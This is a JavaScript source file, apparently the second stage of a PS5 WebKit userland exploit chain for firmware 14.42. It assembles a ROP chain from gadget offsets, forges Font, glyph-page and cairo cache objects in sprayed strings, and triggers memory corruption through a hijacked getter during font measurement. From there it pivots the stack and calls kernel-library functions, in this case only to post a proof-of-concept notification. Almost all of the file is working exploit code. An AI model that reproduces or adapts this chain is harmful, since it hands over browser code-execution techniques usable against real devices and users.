// Probe v14: 14.42 port of the galberik-userland-2.0 userland chain, part 2.
//
// Source: https://github.com/Andrew-dll/galberik-userland-2.0 (MIT),
// chain files notify.js / rop.js / fake.js / exploit.js, by Andriushka.exe
// (Andrew-dll). Loaded after galberik-prims-v1.js and before
// galberik-test-v1.js.
//
// Final stage: one 828-char string at chunk = state.leak.chunk carries the
// ROP chain at U+0x004 (U = chunk + 20), the fake Font / GlyphPage /
// CSSFontAccessor / FontRanges table, and the inline notification request.
// The final round reclaims a fresh cache bucket with a table whose buckets
// point at U+0x14c (cap 2, size 1); the second range append makes size 2.
// The cairo cache-hit path calls wk_pivot with rdi = U+0x004, the chain
// resolves libkernel_web via the errno GOT slot, calls getpid and
// sceKernelSendNotificationRequest, then returns through wk_leave_ret.
// The clean return leaves the WebContent process alive.

//#region notification request
const GB_NOTIFY_TEXT = 'POC, Hi my PS5!';
const GB_REQUEST_MAGIC = 0xffffffff;
const GB_REQUEST_TAG = 1;
const GB_REQUEST_MAGIC_OFFSET = 0x10;
const GB_REQUEST_TAG_OFFSET = 0x2c;
const GB_REQUEST_TEXT_OFFSET = 0x2d;
//#endregion

//#region ROP builder
const GB_ROP_REQUIRED_OFFSETS = [
  'wk_pop_rdi_ret',
  'wk_pop_rsi_ret',
  'wk_pop_rdx_ret',
  'wk_pop_rcx_ret',
  'wk_store_rax_ret',
  'wk_load_rax_rdi_ret',
  'wk_ret',
  'wk_errno_got',
  'lk_errno',
  'lk_notify',
  'add_rax_rcx_ret',
  'push_rax_ret',
  'lk_getpid',
  'wk_pop_rax_ret',
  'wk_pop_r14_ret',
  'wk_leave_ret',
  'jmp_rcx',
];

function gb_require_offsets(offsets, keys) {
  for (const key of keys) {
    if (typeof offsets[key] !== 'number') gb_fail('GB_OFFSET_MISSING', { key });
  }
}

function gb_build_rop_qwords(moduleBase, chunkBase, requestAddr) {
  const LAYOUT = GB_LAYOUT;
  const OFFSETS = GB_OFFSETS_14_42;
  gb_require_offsets(OFFSETS, GB_ROP_REQUIRED_OFFSETS);
  const m = BigInt(moduleBase);
  const U = BigInt(chunkBase) + BigInt(LAYOUT.dataDelta);
  const req = BigInt(requestAddr);
  const q = [];
  const P = (x) => q.push(BigInt.asUintN(64, BigInt(x)));
  const G = (rva) => m + BigInt(rva);

  P(G(OFFSETS.wk_pop_rax_ret));
  P(0n);
  P(G(OFFSETS.wk_ret));
  P(G(OFFSETS.wk_pop_rdi_ret));
  P(G(OFFSETS.wk_errno_got));
  P(G(OFFSETS.wk_load_rax_rdi_ret));
  P(G(OFFSETS.wk_pop_rcx_ret));
  P(BigInt(OFFSETS.lk_getpid) - BigInt(OFFSETS.lk_errno));
  P(G(OFFSETS.add_rax_rcx_ret));
  P(G(OFFSETS.push_rax_ret));
  P(G(OFFSETS.wk_pop_rdi_ret));
  P(U + BigInt(LAYOUT.objects.r1));
  P(G(OFFSETS.wk_store_rax_ret));
  P(G(OFFSETS.wk_pop_rdi_ret));
  P(G(OFFSETS.wk_errno_got));
  P(G(OFFSETS.wk_load_rax_rdi_ret));
  P(G(OFFSETS.wk_pop_rcx_ret));
  P(BigInt(OFFSETS.lk_notify) - BigInt(OFFSETS.lk_errno));
  P(G(OFFSETS.add_rax_rcx_ret));
  P(G(OFFSETS.wk_pop_rdi_ret));
  P(0n);
  P(G(OFFSETS.wk_pop_rsi_ret));
  P(req);
  P(G(OFFSETS.wk_pop_rdx_ret));
  P(BigInt(LAYOUT.notifySize));
  P(G(OFFSETS.wk_pop_rcx_ret));
  P(0n);
  P(G(OFFSETS.push_rax_ret));
  P(G(OFFSETS.wk_pop_rdi_ret));
  P(U + BigInt(LAYOUT.objects.r2));
  P(G(OFFSETS.wk_store_rax_ret));
  P(G(OFFSETS.wk_pop_r14_ret));
  P(U + BigInt(LAYOUT.objects.sf));
  P(G(OFFSETS.wk_pop_rcx_ret));
  P(G(OFFSETS.wk_leave_ret));
  P(G(OFFSETS.wk_pop_rax_ret));
  P(100n);
  P(G(OFFSETS.jmp_rcx));

  if (q.length !== 38) gb_fail('GB_ROP_LENGTH', { n: q.length });
  return { q, chainBytes: q.length * 8 };
}
//#endregion

//#region fake Font and cairo state
function gb_write_fake_font(bytes, moduleBase, chunkBase) {
  const LAYOUT = GB_LAYOUT;
  const OFFSETS = GB_OFFSETS_14_42;
  const U = BigInt(chunkBase) + BigInt(LAYOUT.dataDelta);
  const F = LAYOUT.objects.font;
  const P = LAYOUT.objects.glyphPage;
  const ACC = LAYOUT.objects.accessor;
  const B = LAYOUT.objects.ranges;
  const T = LAYOUT.objects.table;

  gb_write_u64(bytes, F + 0x50, U + BigInt(LAYOUT.objects.sf));
  gb_write_u32(bytes, F + 0x60, 0x41200000);
  gb_write_u8(bytes, F + 0x64, 0);
  gb_write_u64(bytes, F + 0x78, U + BigInt(T));
  gb_write_u8(bytes, F + 0x80, 0);
  gb_write_u8(bytes, F + 0xf8, 0);
  gb_write_u16(bytes, F + 0x11a, 0);

  gb_write_u32(bytes, P, 0x100);
  gb_write_u64(bytes, P + 8, U + BigInt(F));
  gb_write_u16(bytes, P + 0x10, LAYOUT.glyphValue);
  gb_write_u16(bytes, P + 0x12, 0);
  gb_write_u32(bytes, P + 0x30, 0);

  gb_write_u64(bytes, ACC, BigInt(moduleBase) + BigInt(OFFSETS.vtable_trivial_font_accessor));
  gb_write_u32(bytes, ACC + 8, 0x100);
  gb_write_u64(bytes, ACC + 0x10, U + BigInt(F));

  gb_write_u32(bytes, B, 0);
  gb_write_u32(bytes, B + 4, 0x7fffffff);
  gb_write_u64(bytes, B + 8, U + BigInt(ACC));

  gb_write_u32(bytes, T - 16, 0);
  gb_write_u32(bytes, T - 12, 2);
  gb_write_u32(bytes, T - 8, 1);
  gb_write_u32(bytes, T - 4, 2);
  gb_write_u32(bytes, T, 2);
  gb_write_u64(bytes, T + 8, U + BigInt(P));
  gb_write_u32(bytes, T + 16, LAYOUT.triggerChar >> 4);
  gb_write_u64(bytes, T + 24, U + BigInt(P));
}

function gb_write_fake_cairo(bytes, moduleBase, chunkBase) {
  const LAYOUT = GB_LAYOUT;
  const OFFSETS = GB_OFFSETS_14_42;
  const U = BigInt(chunkBase) + BigInt(LAYOUT.dataDelta);
  const SF = LAYOUT.objects.sf;
  const HT = LAYOUT.objects.hashTable;
  const BK = LAYOUT.objects.backend;

  gb_write_u64(bytes, SF + 0x190, 0n);
  gb_write_u64(bytes, SF + 0x198, U + BigInt(HT));
  gb_write_u64(bytes, SF + 0x1a0, 0n);
  gb_write_u32(bytes, SF + 0x1b0, 0);
  gb_write_u32(bytes, SF + 0x1b4, 0);
  gb_write_u64(bytes, SF + 0x1e0, U + BigInt(BK));
  gb_write_u64(bytes, LAYOUT.objects.backendFn, BigInt(moduleBase) + BigInt(OFFSETS.wk_pivot));

  const cacheSlot = HT + ((LAYOUT.glyphValue & 0x1f) + 1) * 8;
  gb_write_u64(bytes, HT, BigInt(moduleBase) + BigInt(OFFSETS.wk_ret_true));
  gb_write_u64(bytes, cacheSlot, U + 0x1d4n);
  gb_write_u64(bytes, 0x1d4, BigInt(LAYOUT.glyphValue));
}
//#endregion

//#region final chunk and final table
function gb_build_final_chunk_bytes(moduleBase, chunkBase, requestAddr) {
  const LAYOUT = GB_LAYOUT;
  const bytes = new Uint8Array(LAYOUT.chars);
  const { q } = gb_build_rop_qwords(moduleBase, chunkBase, requestAddr);
  for (let i = 0; i < q.length; i += 1) gb_write_u64(bytes, LAYOUT.objects.sf + 8 * i, q[i]);
  gb_write_fake_font(bytes, moduleBase, chunkBase);
  gb_write_fake_cairo(bytes, moduleBase, chunkBase);
  const off = LAYOUT.inlineRequestOffset;
  gb_write_u32(bytes, off + GB_REQUEST_MAGIC_OFFSET, GB_REQUEST_MAGIC);
  gb_write_u32(bytes, off + GB_REQUEST_TAG_OFFSET, GB_REQUEST_TAG);
  for (let i = 0; i < GB_NOTIFY_TEXT.length; i += 1) bytes[off + GB_REQUEST_TEXT_OFFSET + i] = GB_NOTIFY_TEXT.charCodeAt(i) & 0x7f;
  bytes[off + GB_REQUEST_TEXT_OFFSET + GB_NOTIFY_TEXT.length] = 0;
  return bytes;
}

function gb_final_table_bytes(chunkBase) {
  const LAYOUT = GB_LAYOUT;
  return gb_build_table_bytes({
    buffer: BigInt(chunkBase) + BigInt(LAYOUT.dataDelta) + BigInt(LAYOUT.objects.ranges),
    cap: 2,
    size: 1,
  });
}
//#endregion

//#region final round
function gb_gc_pressure() {
  for (let i = 0; i < 32; i += 1) new Uint8Array(0x1000);
  for (let i = 0; i < 128; i += 1) new Array(32768).fill(13.37);
  for (let i = 0; i < 64; i += 1) new Uint8Array(0x100000);
  if (typeof globalThis.gc === 'function') {
    try {
      globalThis.gc();
    } catch (ignore) {}
  }
}

function gb_stage_final_spray(config) {
  const bytes = gb_build_final_chunk_bytes(config.moduleBase, config.chunk, config.requestAddr);
  const out = [];
  for (let i = 0; i < config.finalSpray; i += 1) out.push(gb_bytes_to_flat_string(bytes));
  return out;
}

function gb_run_final_round(config, family) {
  const LAYOUT = GB_LAYOUT;
  if (!gb_state.leak || gb_state.leak.chunk === null || gb_state.leak.chunk === undefined) gb_fail('GB_FINAL_NO_LEAK');
  const nKeys = config.keysInGetter;
  const sprayN = config.finalSpray;
  const chunkBase = BigInt(gb_state.leak.chunk);
  const bytes = gb_final_table_bytes(chunkBase);
  if (!family) gb_fail('GB_FINAL_NO_FAMILY');
  const spray = [];
  gb_add_family(family, null);
  let triggered = false;

  gb_install_then_getter(() => {
    if (triggered) return;
    triggered = true;
    for (let k = 0; k < nKeys; k += 1) {
      try {
        gb_measure(family + ', sans-serif', 30 + k);
      } catch (ignore) {}
    }
    for (let k = 0; k < sprayN; k += 1) {
      try {
        spray.push(gb_bytes_to_flat_string(bytes));
      } catch (ignore) {}
    }
  });

  gb_sync_mark(
    'GB-SYNC-FINAL',
    'stage=final|family=' + family + '|chunk=' + gb_hex64(chunkBase) + '|keys=' + nKeys + '|spray=' + sprayN,
  );
  let triggerErr = '';
  try {
    gb_measure(family, 10, String.fromCharCode(LAYOUT.triggerChar));
  } catch (e) {
    triggerErr = gb_err_text(e);
  } finally {
    gb_restore_then_getter();
  }

  const target = chunkBase + BigInt(LAYOUT.dataDelta) + BigInt(LAYOUT.objects.ranges);
  let hit = null;
  for (let i = 0; i < spray.length; i += 1) {
    for (let b = 0; b < LAYOUT.bucketCount; b += 1) {
      const st = gb_bucket_state(spray[i], b);
      if (st.size === 2 && st.cap === 2 && st.buffer === target) {
        hit = { i, b };
        break;
      }
    }
    if (hit) break;
  }
  const changed = [];
  let diag = null;
  if (!hit) {
    for (let i = 0; i < spray.length; i += 1) {
      for (let b = 0; b < LAYOUT.bucketCount; b += 1) {
        const st = gb_bucket_state(spray[i], b);
        if (st.size !== 1 || st.cap !== 2 || st.buffer !== target) {
          changed.push([i, b, st.size, st.cap, gb_hex64(st.buffer)]);
        }
      }
    }
    diag = {
      target: gb_hex64(target),
      changed: changed.slice(0, 16),
      changedCount: changed.length,
      getterCalls: gb_then_getter_calls(),
      sprayLen: spray.length,
      triggered,
      triggerErr,
    };
  }
  gb_log(
    'MEASURE-GB-FINAL-ROUND',
    'family=' + family +
      '|ok=' + (hit ? 1 : 0) +
      '|hit=' + (hit ? hit.i + ':' + hit.b : 'none') +
      '|target=' + gb_hex64(target) +
      '|getterCalls=' + gb_then_getter_calls() +
      '|sprayLen=' + spray.length +
      '|triggered=' + (triggered ? 1 : 0) +
      '|triggerErr=' + triggerErr,
  );
  if (!hit && changed.length) {
    gb_log(
      'MEASURE-GB-FINAL-DIAG',
      'target=' + gb_hex64(target) + '|' +
        changed
          .slice(0, 8)
          .map((x) => 'i' + x[0] + 'b' + x[1] + '=' + x[2] + ',' + x[3] + ',' + x[4])
          .join(';'),
    );
  }
  return { ok: !!hit, family, diag, triggerErr, hit };
}
//#endregion
